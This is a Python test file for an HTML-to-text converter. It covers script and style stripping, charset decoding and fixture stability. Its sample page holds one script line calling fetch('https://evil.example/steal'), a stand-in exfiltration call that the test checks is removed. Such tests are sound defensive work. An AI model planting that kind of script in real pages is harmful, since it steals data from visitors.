"""HTML to text, and the idempotence the captured fixtures rely on."""

from __future__ import annotations

from conftest import FIXTURES

from provaforge.htmltext import body_to_text, html_to_text, tidy_text

PAGE = """<!DOCTYPE html>
<html><head><title>Advisory</title><style>p { color: red }</style>
<script>fetch("https://evil.example/steal")</script></head>
<body><nav><a href="/x">Home</a></nav>
<h1>Security &amp; advisory</h1>
<p>The issue only affects nginx if the
   &quot;resolver&quot; directive is used.</p>
<pre>LoginGraceTime 0</pre>
<ul><li>one</li><li>two</li></ul>
<noscript>enable scripts</noscript>
<p>caf&eacute;&nbsp;au lait</p>
</body></html>"""


def test_html_is_reduced_to_text_without_scripts_or_styles():
    text = html_to_text(PAGE)
    assert "evil.example" not in text and "color: red" not in text and "enable scripts" not in text
    assert "Advisory" not in text  # the head, title included, is dropped
    assert "Security & advisory" in text
    assert 'The issue only affects nginx if the\n"resolver" directive is used.' in text
    assert "LoginGraceTime 0" in text
    assert "one\n\ntwo" in text or "one\ntwo" in text
    assert "café au lait" in text


def test_body_to_text_picks_the_decoder_by_content_type():
    assert body_to_text(PAGE.encode(), "text/html; charset=utf-8").startswith("Home")
    assert body_to_text(b"plain  text \r\n\r\n\r\n next", "text/plain") == "plain text\n\nnext"
    assert body_to_text("caf\xe9".encode("latin-1"), "text/plain; charset=iso-8859-1") == "café"
    assert body_to_text(b"<html><body><p>sniffed</p></body></html>", "") == "sniffed"
    assert body_to_text(b"a\x00b\x07c", "text/plain") == "abc"


def test_a_charset_a_page_names_cannot_break_the_decoder():
    """Python has codecs that raise on ordinary input (idna, punycode) or are no charsets (rot13, hex)."""
    body = ("a" * 80 + ".text caf\u00e9").encode()
    for name in ("idna", "punycode", "rot13", "hex", "zlib", "undefined", "unicode_escape", "utf-7", "nonsense"):
        assert body_to_text(body, f"text/plain; charset={name}") == body.decode()


def test_captured_text_fixtures_are_stable_under_the_same_reduction():
    for path in sorted((FIXTURES / "http").glob("*.txt")):
        text = path.read_text(encoding="utf-8")
        assert tidy_text(text) + "\n" == text, path.name
